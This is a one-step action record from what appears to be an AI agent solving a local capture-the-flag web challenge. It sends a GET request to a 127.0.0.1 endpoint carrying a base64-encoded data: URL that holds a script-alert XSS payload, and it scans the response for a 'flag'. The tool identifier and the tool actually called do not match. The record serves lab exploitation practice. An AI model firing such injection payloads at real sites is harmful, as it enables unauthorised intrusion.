# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~30s, 若安装失败则改用 curl + grep 分析响应提取 flag","directly_call_identifier":"install_chromium_browser","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32807","concurrent":1,"keyword":"flag","max-body-size":16384,"method":"GET","paths":"/page?url=data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=","timeout":60}}
```

